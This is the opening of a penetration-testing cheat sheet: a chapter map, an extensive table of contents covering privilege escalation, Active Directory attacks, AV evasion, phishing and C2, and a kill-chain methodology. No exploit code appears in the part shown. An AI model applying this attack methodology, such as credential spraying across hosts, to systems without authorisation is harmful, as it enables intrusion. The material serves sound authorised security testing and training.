# The Comprehensive Penetration Testing Cheat Sheet — From Enumeration to Root/SYSTEM

> Operational guide for infrastructure, web, database, Active Directory and cloud penetration testing


## About this document

This document is a stand-alone operational cheat sheet for penetration testing: a single tree structure starting from **Basic Enumeration** and continuing to **Privilege Escalation to root/SYSTEM**, **Lateral Movement**, **Active Directory**, **Web and Database Attack**, **Password Attacks and Cracking**, **AV Bypass**, **Phishing**, **C2** and **Cloud**. Each section is provided with a prepared command, an explanation of "why/when" and a diagnostic sign.

### Chapter map

| Chapter | Subject | Position in the attack chain  |
| ------- | -------------------------------------------------------------------------------- | ----------------------------- |
| 0 | Methodology, Scope, Evidence, OPSEC | Before starting               |
| 1 | Discovery and Port Scan | Recon                         |
| 2 | "Port → Action" table | decision bridge               |
| 3 | Service-by-service enumeration | Deep Recon                    |
| 4 | Foothold, Shell, file transfer, payload | Early access                  |
| 5 | Local Enumeration | After Shell                   |
| 6 | Linux PrivEsc | root                          |
| 7 | Windows PrivEsc | SYSTEM/Admin                  |
| 8 | Active Directory | Domain Admin                  |
| 9 | Pivoting and Tunneling | Movement in the network       |
| 10 | Post-Exploitation and Loot | Consolidation and collection  |
| 11 | Web Deep Dive (SQLi, XSS, LFI, SSTI, SSRF, XXE, JWT, Deserialization, Smuggling) | Access to the application     |
| 12 | Databases (MSSQL, MySQL, PostgreSQL, Oracle, Mongo, Redis, ES) | Database Exploitation and RCE |
| 13 | Password Attacks and Cracking | Access and lateral movement   |
| 14 | Client-Side and AV Evasion | Payload delivery              |
| 15 | Phishing and Credential Harvesting | Early access                  |
| 16 | Metasploit and C2 Frameworks | Command and control           |
| 17 | Cloud and container (AWS/Azure/GCP/K8s) | Expand to the cloud           |
| 18 | Reporting, Cleanup and Checklists | end of work                   |
| 19 | Functional attachments (Reverse Shell, File Transfer, GTFOBins, Hashcat, Ports) | Quick access                  |

### Conventions

```text
$IP target address $LHOST attacker address (Kali)
$LPORT Listener port $DC Domain Controller address
$USER valid username $PASS valid password
$DOMAIN Domain (corp.local) $NS Name Server
FUZZ replaces the wordlist in ffuf
<TARGET> Place the actual value
```

- Numbering is hierarchical (chapter.section.subsection) and references within the text refer to these numbers.
- Before running, set the variables and match the paths to the target environment.
- In the real environment, check the scope and rules of engagement (RoE) before any offensive action.

### How to use

1. Start with chapter 1 and convert the scan output to "next action" in chapter 2.
2. For each open port, open the same service section in Chapter 3.
3. After Foothold, work through Chapter 5 and then 6 or 7.
4. If domain exists, Chapter 8; If the network is internal, Chapter 9.
5. For the web and databases, read Chapters 11 and 12 more deeply.
6. Finally, complete Chapter 18 (Cleanup and Reporting).

## Table of contents

- **0. Methodology, scope and operations management**
  - 0.1 Master Kill-Chain
  - 0.2 Summary practical methodology
  - 0.3 Golden Rules
  - 0.4 Methodology additions
  - 0.5 operation life cycle (from zero to root)
  - 0.6 Operational rules that determine test quality
  - 0.7 Preparing the test environment
    - 0.7.1 note taking format (each host is a file)
  - 0.8 Evidence Handling
  - 0.9 OPSEC and noise control
  - 0.10 Common Traps (Anti-Patterns)
  - 0.11 Time estimation and prioritization
  - 0.12 "When what to do" decision map
- **1. Discovery and Port Scanning**
  - 1.1 Discovery of live hosts
  - 1.2 Fast port scan (the first step on any host)
  - 1.3 Full scan with service detection
  - 1.4 Full scan of all ports (always run in background)
  - 1.5 UDP scanning (run in parallel with TCP — don't forget UDP)
  - 1.6 Discovery of internal hosts (after the first foothold)
  - 1.7 Scan from the inside (web sweep on the internal network)
  - 1.8 Port Scan from within Windows (without nmap)
  - 1.9 Manual banner grab
- **2. Open Port Decision Table → Action**
- **3. Service-by-service enumeration**
  - 3.1 FTP (21)
  - 3.2 SSH (22)
  - 3.3 SMTP (25/465/587)
  - 3.4 DNS (53)
  - 3.5 HTTP / HTTPS (80/443/8080/8000/8443) — the most important vector
    - 3.5.1 Web decision tree (complete)
    - 3.5.2 Directory identification and discovery
    - 3.5.3 WordPress
    - 3.5.4 LFI → RCE (tree)
    - 3.5.5 SQL Injection (tree)
    - 3.5.6 Webshell upload (tree)
    - 3.5.7 Git Exposure
    - 3.5.8 Common Web CVEs
    - 3.5.9 Jenkins RCE
  - 3.6 NFS / RPC (111 / 2049)
  - 3.7 SMB / RPC (135 / 139 / 445)
  - 3.8 MSSQL (1433)
  - 3.9 MySQL (3306) / PostgreSQL (5432)
  - 3.10 RDP (3389)
  - 3.11 WinRM (5985 / 5986)
  - 3.12 Mail Servers (IMAP/POP3/Submission)
  - 3.13 r-services (512-514), X11 (6000) and NFSv4
  - 3.14 VPN and Remote Access Appliances
  - 3.15 SNMP (161/udp)
  - 3.16 Redis (6379) / Oracle (1521)
  - 3.17 Uncommon Services (Dante Specific Ports/Write-Ups)
    - 3.17.1 FreeSWITCH (8021)
    - 3.17.2 Aerospike (3003) — CVE-2020-13151
    - 3.17.3 Usermin (20000)
    - 3.17.4 Vesta (8083)
    - 3.17.5 UniSQL / Mouse Server (1978) — Exploit-DB 49601
    - 3.17.6 JDWP (8000) — Java Debug Wire Protocol
    - 3.17.7 SQLite DB leaked from the web
  - 3.18 LDAP (389 / 636 / 3268 / 3269)
  - 3.19 Kerberos (88)
  - 3.20 VNC (5900 / 5800)
  - 3.21 IPMI (623/UDP)
  - 3.22 Docker API (2375 / 2376) and containerd
  - 3.23 Kubernetes (6443 / 10250 / 10255 / 2379 / 30000-32767)
  - 3.24 Elasticsearch (9200 / 9300)
  - 3.25 Memcached (11211)
  - 3.26 rsync (873)
  - 3.27 TFTP (69/UDP)
  - 3.28 NTP (123/UDP)
  - 3.29 WebDAV (80/443/8080)
  - 3.30 Apache Tomcat (8080 / 8009)
  - 3.31 Jenkins (8080 / 50000)
  - 3.32 GitLab / Jira / Confluence / Harbor
  - 3.33 SMTP Deep (25 / 465 / 587)
  - 3.34 DNS Deep (53)
  - 3.35 SNMP Deep (161/UDP)
  - 3.36 Less Common Services — Quick Check
- **4. Foothold, Shell and file transfer**
  - 4.1 reverse shell selection tree
  - 4.2 Reverse Linux shells
  - 4.3 Reverse Windows shells
  - 4.4 TTY Upgrade (necessary on Linux)
  - 4.5 File transfer (all modes)
  - 4.6 PHP Wrapper
    - 4.6.1 php://filter
  - 4.7 Test
  - 4.8 Usage
    - 4.8.1 PHP Webshell
  - 4.9 "CMD" or "PowerShell"
  - 4.10 Powercat
    - 4.10.1 eval()
  - 4.11 Shell stabilization (full TTY)
  - 4.12 Payload matrix with msfvenom
  - 4.13 Egress and port selection
- **5. Local Enumeration after shell**
  - 5.1 Chapter 5 decision tree
  - 5.2 Implementation of linPEAS / winPEAS
  - 5.3 Observing with pspy (gold — things linPEAS doesn't see)
- **6. Linux Privilege Escalation**
  - 6.1 🌳 Linux PrivEsc main decision tree
  - 6.2 Step 0: Basic information
  - 6.3 disk group
    - 6.3.1 Enumeration
    - 6.3.2 Diagnosis
    - 6.3.3 Exploitation
  - 6.4 docker group
  - 6.5 group lxd / lxc
  - 6.6 sudo misconfiguration
    - 6.6.1 Enumeration (continued)
    - 6.6.2 Diagnosis (continued)
    - 6.6.3 The sudo tree
    - 6.6.4 Exploitation (continued)
    - 6.6.5 Why does it work?
  - 6.7 SUID / SGID
    - 6.7.1 Enumeration (continued)
    - 6.7.2 SUID tree
    - 6.7.3 Exploitation (continued)
    - 6.7.4 Why does it work? (continued)
  - 6.8 Screen 4.5.0 SUID
  - 6.9 Capabilities
  - 6.10 Cron Jobs
    - 6.10.1 Enumeration (continued)
    - 6.10.2 Diagnosis (continued)
    - 6.10.3 cron tree
    - 6.10.4 Exploitation (continued)
    - 6.10.5 Why does it work? (continued)
  - 6.11 Python Library/Module Hijacking
    - 6.11.1 Enumeration (continued)
    - 6.11.2 Diagnosis (continued)
    - 6.11.3 Exploitation (continued)
    - 6.11.4 Why does it work? (continued)
  - 6.12 Tar / Wildcard Injection
  - 6.13 Kernel Exploits
    - 6.13.1 Enumeration (continued)
    - 6.13.2 Diagnosis (continued)
    - 6.13.3 Exploitation — Dirty Pipe (CVE-2022-0847)
    - 6.13.4 Why does it work? (continued)
  - 6.14 Polkit — PwnKit (CVE-2021-4034) and CVE-2021-3560
    - 6.12.1 PwnKit (CVE-2021-4034)
    - 6.12.2 Polkit CVE-2021-3560
  - 6.15 Sensitive and writable files
  - 6.16 Chained ZIP Backup
  - 6.17 SSH Key Injection (for persistence/login)
  - 6.18 FTP id_rsa Harvest
  - 6.19 Writable Root Script (example Aerospike / asadm)
  - 6.20 ENUM & ATTACK
    - 6.20.1 Guide to detecting and executing Linux access escalation attacks
    - 6.20.2 Step Zero: First of all, run these (on Linux target machine)
    - 6.20.3 Diagnosis Table: If you see this → go to this attack
    - 6.20.4 Attack 1: User Trails (finding password in file or environment variable)
    - 6.20.5 Attack 2: Service Footprints (password hunting in the process or network)
    - 6.20.6 Attack 3: Cron Jobs (abuse of timing)
    - 6.20.7 Attack 4: Writable /etc/passwd (creating a new root user)
    - 6.20.8 Attack 5: SUID Binaries (programs with root access)
    - 6.20.9 Attack 6: Capabilities
    - 6.20.10 Attack 7: Sudo Abuse
    - 6.20.11 Attack 8: Kernel Exploit
    - 6.20.12 Attack 9: Automated Enumeration
    - 6.20.13 Quick Decision Summary (Tree)
    - 6.20.14 First step: detection (find out which tunnel to hit)
  - 6.21 Systematic Workflow of Version Check and CVE
  - 6.22 CVE-2025-32463 — sudo -R (chroot) + NSS → root
  - 6.23 Quick checklist of sudo versions
- **7. Windows Privilege Escalation**
  - 7.1 🌳 Main Windows PrivEsc decision tree
  - 7.2 Step 0: Basic information
  - 7.3 Privileges (whoami /priv)
  - 7.4 Potato Family (SeImpersonate → SYSTEM)
    - 7.4.1 Exploitation
    - 7.4.2 Why does it work?
  - 7.5 whoami /groups (UAC)
  - 7.6 Patch level / Kernel (MS17-010 etc.)
    - 7.6.1 Enumeration
    - 7.6.2 Diagnosis
    - 7.6.3 Exploitation (continued)
    - 7.6.4 Why does it work? (continued)
  - 7.7 Unquoted Service Path
    - 7.7.1 Enumeration (continued)
    - 7.7.2 Diagnosis (continued)
    - 7.7.3 Tree
    - 7.7.4 Exploitation (continued)
    - 7.7.5 Why does it work? (continued)
  - 7.8 Service ACL Abuse (ChangeConfig)
  - 7.9 PowerUp — Modifiable Service Binary
  - 7.10 UAC Bypass (AutoElevate)
    - 7.10.1 Enumeration (continued)
    - 7.10.2 Diagnosis (continued)
    - 7.10.3 Exploitation (continued)
    - 7.10.4 Upgrade to SYSTEM (after High Integrity)
    - 7.10.5 Why does it work? (continued)
  - 7.11 Scheduled Tasks
  - 7.12 Vulnerable third-party software
    - 7.12.1 Druva InSync (Vulnerable Version) — Details
  - 7.13 Credential Harvesting (Windows)
    - 7.11.1 Registry and files
    - 7.11.2 PowerShell History (Gold)
    - 7.11.3 PuTTY sessions (plaintext password)
    - 7.11.4 SAM/SYSTEM/SECURITY dump
    - 7.11.5 LSASS dump with comsvcs.dll
    - 7.11.6 windows.old (if present) via evil-winrm
    - 7.11.7 LocalAccountTokenFilterPolicy
    - 7.11.8 admintool.exe Hash Compare
  - 7.14 Enumerating Windows
    - 7.14.1 SID (Security Identifier)
    - 7.14.2 Situational Awareness
    - 7.14.3 Hidden in Plain View
    - 7.14.4 Information Goldmine PowerShell
    - 7.14.5 Automated Enumeration
  - 7.15 Leveraging Windows Services
    - 7.15.1 Service Binary Hijacking
    - 7.15.2 DLL Hijacking
    - 7.15.3 Unquoted Service Paths
    - 7.15.4 Scheduled Tasks
  - 7.16 Using Exploits
    - 7.16.1 Kernel Exploit
    - 7.16.2 SeImpersonatePrivilege
  - 7.17 Windows Privilege Escalation
    - 7.17.1 The "TL;DR" Strategy
    - 7.17.2 1. PrivescCheck.ps1 — by itm4n
    - 7.17.3 ⚡ 2. PowerUp.ps1 — by HarmJ0y
    - 7.17.4 3. Seatbelt.exe — by GhostPack
    - 7.17.5 5. Exam day workflow
    - 7.17.6 Pro Tips
  - 7.18 NetExec (NXC) + Impacket + PEAS Cheat Sheet
    - 7.18.1 1. NetExec (NXC) — The New CME
    - 7.18.2 2. Impacket Cheat Sheet
    - 7.18.3 3. WinPEAS / LinPEAS — Fast Triage Guide
    - 7.18.4 4. The PEAS Analysis Strategy (your main solution)
    - 7.18.5 Pro Tips (continued)
  - 7.19 GPO
- **8. Active Directory**
  - 8.1 Domain Enumeration
  - 8.2 nxc Multi-Protocol Check
  - 8.3 nxc WinRM with user/hash list
  - 8.4 nxc Local Auth
  - 8.5 ASREPRoast
  - 8.6 Kerberoasting
  - 8.7 DCSync (GetChangesAll)
  - 8.8 Pass-the-Hash
  - 8.9 BloodHound
  - 8.10 evil-winrm
  - 8.11 impacket-psexec
  - 8.12 MSSQL with windows-auth and xp_cmdshell
  - 8.13 Mimikatz
  - 8.14 LSA Secrets / DefaultPassword / DPAPI / DCC2
  - 8.15 ntdsutil IFM (Domain Controller)
  - 8.16 lsassy
  - 8.17 Hashcat NTLM
  - 8.18 AD decision tree
  - 8.19 Hash identification and extraction tools (Enumeration & Exploitation)
    - 8.19.1 GetUserSPNs.py (Kerberoasting)
    - 8.19.2 GetNPUsers.py (AS-REP Roasting)
    - 8.19.3 psexec.py
    - 8.19.4 wmiexec.py
    - 8.19.5 smbexec.py
    - 8.19.6 secretsdump.py
    - 8.19.7 wmiexec.py (continued)
    - 8.19.8 smbserver.py
    - 8.19.9 ntlmrelayx.py
    - 8.19.10 Summary table for quick recall
    - 8.19.11 Golden tip for practical test
    - 8.19.12 Enumeration - defining our goals
    - 8.19.13 Active Directory - enumeration using legacy Windows tools
    - 8.19.14 Enumerating Active Directory using PowerShell and .NET classes
    - 8.19.15 Adding search functionality to our script
    - 8.19.16 AD enumeration with PowerView
    - 8.19.17 Enumerating operating systems
    - 8.19.18 Getting an overview - permissions and logged on users
    - 8.19.19 Enumeration through service principal names
    - 8.19.20 Enumerating object permissions
    - 8.19.21 Enumerating domain shares
    - 8.19.22 Collecting data with SharpHound
    - 8.19.23 Analysing data using BloodHound
  - 8.20 Decision Table: If you see this → go for this attack!
    - 8.20.1 Mode 1: I am only Domain User → Basic Enumeration with net.exe
    - 8.20.2 Mode 2: I want to look more professional → PowerShell + .NET Script
    - 8.20.3 Mode 3: I want it to be easier → PowerView (Ready!)
    - 8.20.4 Mode 4: I want to see who is online → Session Enumeration
    - 8.20.5 Mode 5: I want to see the services → SPN Enumeration
    - 8.20.6 Mode 6: I want to see the permissions → ACL Enumeration
    - 8.20.7 Mode 7: I want to see shared files → Share Enumeration
    - 8.20.8 Mode 8: I want to see everything → BloodHound (automatic!)
  - 8.21 Final Cheat Sheet
  - 8.22 Attacking Active Directory Authentication
    - 8.22.1 NTLM Authentication
  - 8.23 Analysis of Lateral Movement scenarios in Active Directory
    - 8.23.1 General scenario
    - 8.23.2 Additional notes and alternative methods
  - 8.24 ADCS — Certificate Service Attack (ESC1..ESC8)
  - 8.25 Delegation — Unconstrained / Constrained / RBCD
  - 8.26 Coercion — Forcing a machine to authenticate
  - 8.27 ACL Abuse — Table Edges
  - 8.28 Trusts, Forest and SID History
  - 8.29 Exchange / SCCM / Domain Vulnerabilities
  - 8.30 DNS and hidden domain layers
- **9. Pivoting and Tunneling**
  - 9.1 Chisel
  - 9.2 Ligolo-ng (the most stable)
  - 9.3 MSF autoroute + socks_proxy
  - 9.4 SSH Dynamic Forwarding
  - 9.5 SSH Remote Port Forward
  - 9.6 Netsh PortProxy
    - 9.6.1 Real example — WinRM on port 8888 + SSH on 2222
  - 9.7 First step: detection (find out which tunnel to hit)
    - 9.7.1 First, see where you are and what network you see
    - 9.7.2 See what tools are on the hacked machine
    - 9.7.3 See what ports the firewall has closed
    - 9.7.4 See if there is DPI or not
  - 9.8 Rapid decision-making map
  - 9.9 Second stage: attack (tunneling)
    - 9.9.1 Attack 1: Socat Port Forward (Simplest - Linux)
    - 9.9.2 Attack 2: SSH Local Port Forward (-L)
    - 9.9.3 Attack 3: SSH Dynamic Port Forward (-D) + Proxychains
    - 9.9.4 Attack 4: SSH Remote Port Forward (-R)
    - 9.9.5 Attack 5: SSH Remote Dynamic Port Forwarding (-R for SOCKS)
    - 9.9.6 Attack 6: sshuttle (VPN-like)
    - 9.9.7 Attack 7: Windows with ssh.exe
    - 9.9.8 Attack 8: Windows with Plink (without OpenSSH)
    - 9.9.9 Attack 9: Windows with Netsh
    - 9.9.10 Attack 10: HTTP Tunneling with Chisel (bypassing DPI)
    - 9.9.11 Attack 11: DNS Tunneling with dnscat2
  - 9.10 Quick Checklist Table
  - 9.11 Part I: Diagnosis commands (I want to know what's going on!)
  - 9.12 Part Two: Decision Table (If this was → go for it!)
    - 9.12.1 Mode 1: SSH works from Target to Kali → SSH Remote Port Forward
    - 9.12.2 Mode 2: Kali can SSH to Target → SSH Local Port Forward
    - 9.12.3 Mode 3: HTTP open but SSH closed → Chisel HTTP Tunnel
    - 9.12.4 Mode 4: Only DNS works → dnscat2 DNS Tunnel
    - 9.12.5 Additional mode: You have less tools → Socat Port Forward
  - 9.13 Cheat Sheet
  - 9.14 Pivot from inside the container (Docker Network)
- **10. Post-Exploitation, Loot and Collecting**
  - 10.1 Linux
  - 10.2 Windows
  - 10.3 Credential hunting on hosts
  - 10.4 Git History Mining
- **11. Web Deep Dive — From XSS to Deserialization**
  - 11.1 Introduction to Web Application Attacks
    - 11.1.1 Web Application Assessment Methodology
  - 11.2 Cross-Site Scripting
    - 11.2.1 Stored vs Reflected XSS Theory
    - 11.2.2 JavaScript Refresher
    - 11.2.3 Identifying XSS Vulnerabilities
    - 11.2.4 Basic XSS
    - 11.2.5 Privilege Escalation via XSS
  - 11.3 Common Web Application Attacks
    - 11.3.1 Absolute vs Relative Paths
    - 11.3.2 Identifying and Exploiting Directory Traversals
    - 11.3.3 Encoding Special Characters
    - 11.3.4 Local File Inclusion (LFI)
    - 11.3.5 PHP Wrappers
    - 11.3.6 Remote File Inclusion (RFI)
    - 11.3.7 Using Executable Files
    - 11.3.8 Using Non-Executable Files
    - 11.3.9 OS Command Injection
  - 11.4 Sinks by language (LFI → RCE)
  - 11.5 PHP Wrappers
  - 11.6 Chain LFI → RCE
  - 11.7 SQLMap Cheat Sheet
    - 11.7.1 Basic concepts
    - 11.7.2 Initial identification
    - 11.7.3 Getting databases
    - 11.7.4 Injection techniques
    - 11.7.5 Getting a shell and gaining system access
    - 11.7.6 Bypassing WAF and Protections
    - 11.7.7 Authentication (Auth)
    - 11.7.8 Increasing speed and performance
    - 11.7.9 Actual samples
    - 11.7.10 Common errors and solutions
    - 11.7.11 Golden keys that you always remember
  - 11.8 SSTI — Server-Side Template Injection
  - 11.9 SSRF — Server-Side Request Forgery
  - 11.10 XXE — XML External Entity
  - 11.11 Deserialization — PHP / Java / .NET / Python / Node
  - 11.12 JWT / OAuth / SAML
  - 11.13 Request Smuggling / Cache Poisoning / Host Header
  - 11.14 CORS / CSRF / Clickjacking / postMessage
  - 11.15 Prototype Pollution / DOM Clobbering
  - 11.16 GraphQL / API / BOLA
  - 11.17 WebSockets and Race Conditions
  - 11.18 Authentication, Session and Access
  - 11.19 Technology-oriented checklist
  - 11.20 Automation and Wordlist
  - 11.21 WordPress Deep Dive
  - 11.22 SPA analysis and endpoint extraction from JavaScript
  - 11.23 Discover API documentation (Swagger/OpenAPI/GraphQL)
  - 11.24 Content-Type as SSTI signal
  - 11.25 SSTI in action — engine detection and vulnerable field detection
  - 11.26 SSTI → RCE → Shell
  - 11.27 API Token Abuse — From Token to Admin
  - 11.28 Complete chain: SPA → API → SSTI → RCE
- **12. Databases — Enumeration, Exploit and RCE**
  - 12.1 MSSQL
  - 12.2 MySQL
    - 12.2.1 UDF
  - 12.3 PostgreSQL
  - 12.4 Oracle
  - 12.5 SQLITE
  - 12.6 IBM DB2
    - 12.6.1 PostgreSQL (your case)
    - 12.6.2 Before execution, definitely
  - 12.7 MSSQL (continued)
    - 12.7.1 auth
  - 12.8 MySQL (continued)
    - 12.8.1 auth (continued)
  - 12.9 PostgreSQL (continued)
    - 12.9.1 auth (continued)
  - 12.10 Oracle (continued)
    - 12.10.1 auth (continued)
  - 12.11 MongoDB
    - 12.11.1 auth (continued)
    - 12.11.2 Quick Check: Am I Sysadmin/Admin?
    - 12.11.3 One-Liners for Fast Pentesting
  - 12.12 comparison table of database management commands
  - 12.13 General SQL commands (common to most systems)
  - 12.14 Advanced and security commands (for Pentest)
    - 12.14.1 in MySQL (to read system files)
    - 12.14.2 in MSSQL (to execute system commands)
    - 12.14.3 in PostgreSQL (to read the file)
  - 12.15 NoSQL Injection — MongoDB
  - 12.16 Redis — RCE scenarios
  - 12.17 Elasticsearch / Kibana
  - 12.18 Cassandra / CouchDB / InfluxDB
  - 12.19 Privesc through the database
  - 12.20 Embedded Databases and Local Files
  - 12.21 Message Queue Exploitation — RabbitMQ / Celery / Redis
    - 12.21.1 Access to RabbitMQ Management
    - 12.21.2 Detect message format (Celery)
    - 12.21.3 Subscribe on Redis Pub/Sub before Trigger
    - 12.21.4 Alternate Routes
- **13. Password Attacks and Cracking**
  - 13.1 Password Cracking
    - 13.1.1 Symmetric Encryption
    - 13.1.2 Hash
    - 13.1.3 hashcat
    - 13.1.4 Cracking Methodology
    - 13.1.5 Password Manager
    - 13.1.6 SSH Private Key Passphrase
    - 13.1.7 Cracking NTLM
    - 13.1.8 Passing NTLM
    - 13.1.9 Cracking Net-NTLMv2
    - 13.1.10 Relaying Net-NTLMv2
  - 13.2 Password Attacks
    - 13.2.1 SSH
  - 13.3 Attack 1: SSH Brute Force (non-standard port)
  - 13.4 Attack 2: RDP Password Spraying
  - 13.5 Attack 3: HTTP POST Login Form
  - 13.6 Attack 4: Cracking the hash with Hashcat (example SHA-256)
  - 13.7 Attack 5: Mutating Wordlists (Rule-based Attack)
  - 13.8 Attack 6: KeePass Master Password Cracking
  - 13.9 Attack 7: SSH Private Key Passphrase Cracking
  - 13.10 Attack 8: NTLM Hash Dump with Mimikatz
  - 13.11 Attack 9: Pass-the-Hash (no crack!)
  - 13.12 Attack 10: Net-NTLMv2 Capture with Responder
  - 13.13 Attack 11: Net-NTLMv2 Relay (no crack!)
  - 13.14 Attack 12: Bypassing Credential Guard with SSP Injection
  - 13.15 Quick Checklist Table
  - 13.16 Golden Rules of Password Attack
  - 13.17 Common Default Credentials
  - 13.18 Creating a targeted Wordlist
  - 13.19 Password Manager and Encrypted Files
- **14. Client-Side Attacks and AV Evasion**
  - 14.1 config.Library-ms
    - 14.1.1 Library file XML structure
  - 14.2 automatic_configuration.lnk
    - 14.2.1 Practical example
  - 14.3 Scenario 1 – EXE Injection with Shellter
  - 14.4 Scenario 2 – PowerShell Payload with Veil
  - 14.5 Red Team / AV Evasion Flow Cheat Sheet (All-in-One)
    - 14.5.1 File Analysis Path
    - 14.5.2 Detection Bypass
    - 14.5.3 Payload Creation Path
    - 14.5.4 Delivery
    - 14.5.5 Execution
    - 14.5.6 AV Evasion (Advanced Tools)
    - 14.5.7 Shellter Path (EXE Injection)
    - 14.5.8 Final Execution Flow
  - 14.6 In-Memory Execution
  - 14.7 Antivirus Evasion
    - 14.7.1 Known vs Unknown Threats
  - 14.8 Table of supplementary tips and methods
  - 14.9 Execution Policy
    - 14.9.1 GPO
  - 14.10 Shellter
    - 14.10.1 32-bit Wine setup
  - 14.11 Payload Delivery Matrix (Client-Side)
  - 14.12 Bypassing Execution Policy and AppLocker
  - 14.13 Bypassing MOTW and AV — practical tips
  - 14.14 Variety of download and execution methods (Download Cradles)
- **15. Phishing and Credential Harvesting**
  - 15.1 Phishing Basics
    - 15.1.1 Phishing 101
    - 15.1.2 Payloads, Misdirection, and Speedbumps
    - 15.1.3 Hands-On Credential Phishing
  - 15.2 Advanced Credential Phishing with Evilginx2
    - 15.2.1 Prerequisites Installation and System Configuration
    - 15.2.2 Cloning and Building Evilginx2
    - 15.2.3 Installation and Directory Setup
    - 15.2.4 Launching Evilginx2
    - 15.2.5 Initial Configuration (Inside Evilginx Console)
    - 15.2.6 Phishlet Configuration
    - 15.2.7 Lure Creation and Configuration
    - 15.2.8 SSL Certificate Management
    - 15.2.9 Attack Execution and Data Collection
  - 15.3 Summary Table of Evilginx2 Commands
  - 15.4 The difference between Evilginx2 and the simple clone method (site cloning section)
  - 15.5 Security and ethical considerations
  - 15.6 Now a very general checklist (the one you were looking for)
    - 15.6.1 External Resources (External Resources) — the most important
    - 15.6.2 Client-side security codes
    - 15.6.3 Dynamic Codes (Dynamic Content)
    - 15.6.4 Backend dependent forms and behaviors
    - 15.6.5 Links and paths (URLs / Paths)
    - 15.6.6 CSS and Layout dependent on the main structure
  - 15.7 Advanced Phishing Techniques and AiTM
- **16. Metasploit and C2 Frameworks**
  - 16.1 The Metasploit Framework
    - 16.1.1 Setup and Work with MSF
  - 16.2 Covenant C2 Framework
    - 16.2.1 Setup and Installation
    - 16.2.2 Creating Listeners and Launchers
    - 16.2.3 Grunt Operations and Tasks
    - 16.2.4 Advanced Features
  - 16.3 Cobalt Strike
    - 16.3.1 Infrastructure Setup
    - 16.3.2 Listeners and Beacons
    - 16.3.3 Malleable C2 Profile
    - 16.3.4 Post-Exploitation with Beacon
    - 16.3.5 Lateral Movement and Pivoting
    - 16.3.6 Cobalt Strike vs Metasploit
  - 16.4 PowerShell Empire
    - 16.4.1 Installation and Setup
    - 16.4.2 Listeners and Stagers
    - 16.4.3 Agents and Modules
    - 16.4.4 Advanced Features (continued)
    - 16.4.5 Empire vs Cobalt Strike vs Metasploit
  - 16.5 General comparison of four frameworks
  - 16.6 Framework Selection Recommendation
  - 16.7 Choice C2 — Comparison table
  - 16.8 Sliver — Quickstart
  - 16.9 Redirector and OPSEC
  - 16.10 Post-Exploitation with Beacon — Procedure
- **17. Cloud and Container — AWS, Azure, GCP, Kubernetes**
  - 17.1 Enumerating AWS Cloud Infrastructure
  - 17.2 Reconnaissance of Cloud Resources on the Internet
    - 17.2.1 Domain and Subdomain Reconnaissance
    - 17.2.2 Service-specific Domains
  - 17.3 Reconnaissance via Cloud Service Provider's API
    - 17.3.1 Publicly Shared Resources
    - 17.3.2 Obtaining Account IDs from S3 Buckets
    - 17.3.3 Enumerating IAM Users in Other Accounts
  - 17.4 Initial IAM Reconnaissance
    - 17.4.1 Examining Compromised Credentials
    - 17.4.2 Scoping IAM permissions
  - 17.5 IAM Resources Enumeration
    - 17.5.1 Choosing Between a Manual or Automated Enumeration Approach
    - 17.5.2 Enumerating IAM Resources
    - 17.5.3 Processing API Response data with JMESPath
    - 17.5.4 Running Automated Enumeration with Pacu
    - 17.5.5 Extracting Insights from Enumeration Data
  - 17.6 AWS — From Credential to Takeover
  - 17.7 Azure — From Token to Subscription
  - 17.8 GCP
  - 17.9 Kubernetes / Container Escape
  - 17.10 CI/CD and supply chain
- **18. Reporting, Cleanup and final checklists**
  - 18.1 Penetration test report structure
  - 18.2 Format of each finding
  - 18.3 Scoring (CVSS 3.1 — Summary)
  - 18.4 Cleanup — Before Delivery
  - 18.5 Delivery and Debrief Session
  - 18.6 Disclosure of Business Risk
  - 18.7 Quick Checklists (Printable)
    - 18.7.1 Linux
    - 18.7.2 Windows
    - 18.7.3 Pivoting
  - 18.8 Key Tools
    - 18.8.1 Linux (continued)
    - 18.8.2 Windows / AD
    - 18.8.3 Web / App
- **19. Application attachments**
  - 19.1 A. Reverse Shell — Complete Matrix
  - 19.2 B. File Transfer
  - 19.3 C. GTFOBins — Quick Table
  - 19.4 D. Hashcat — Commonly Used Modes
  - 19.5 E. Ports Table — Quick Access
  - 19.6 F. Wordlists and Utilities
  - 19.7 G. Installation of tools
  - 19.8 H. Additional tools and test environment
  - 19.9 I. Case study — complete chain from SPA to root
  - 19.10 J. Quick decision table (find → action)
  - 19.11 K. Ten Golden Rules

---

# 0. Methodology, scope and operations management

## 0.1 Master Kill-Chain

```
┌──────────────────────────────────────────────────────────────────────────        ┐
│ 1. DISCOVERY → Live host? (nmap -sn / arp / ping sweep)                          │
│        ↓                                                                         │
│ 2. PORT SCAN → Open port? (nmap -p- → then -sCV on open ports)                   │
│        ↓                                                                         │
│ 3. SERVICE ENUM → For each open port, the corresponding service tree (Chapter 3) │
│        ↓                                                                         │
│ 4. FOOTHOLD → RCE/SQLi/LFI/Upload/CVE/Creds → The first shell                 │
│        ↓                                                                         │
│ 5. SHELL STABILIZE → TTY upgrade + file transfer                                 │
│        ↓                                                                         │
│ 6. LOCAL ENUM → linPEAS/winPEAS/pspy + manual                                    │
│        ↓                                                                         │
│ 7. PRIVESC → Linux or Windows privesc tree → root/SYSTEM                         │
│        ↓                                                                         │
│ 8. LOOT → Mining creds/hash → Crack                                              │
│        ↓                                                                         │
│ 9. AD (if domain) → ASREP/Kerberoast/DCSync/...                                  │
│        ↓                                                                         │
│ 10. PIVOT → chisel/ligolo → Internal network → Back to Chapter 2                 │
│        ↓                                                                         │
│ 11. POST-EX → persistence + collection + cleanup                                 │
└──────────────────────────────────────────────────────────────────────────        ┘
```

## 0.2 Brief practical methodology

```
┌───────────────────────────────────────────────────────────────── ┐
│  1. Discovery        → nmap, fscan, arp, ping sweep, rustscan   │
│  2. Service Enum     → nmap -sV -sC, whatweb, banner grab       │
│  3. Deep Enum        → gobuster, wpscan, enum4linux, smbclient  │
│  4. Foothold         → Web RCE, SQLi, LFI, SMB, MSSQL, Jenkins  │
│  5. Local Enum       → linPEAS, winPEAS, lse.sh, pspy, manual   │
│  6. PrivEsc          → Kernel, SUID, sudo, Service, Potato      │
│  7. Cred Harvest     → config, history, registry, Slack, xlsx   │
│  8. Lateral Movement → chisel, ligolo, socks_proxy, autoroute   │
│  9. Repeat → From step 2 on the new host                        │
└───────────────────────────────────────────────────────────────── ┘
```

## 0.3 Golden Rules

- Always start with the **lowest cost and quietest** test (enumeration before exploit).
- Try every credential you find **on all services and all hosts** (password spray / reuse).
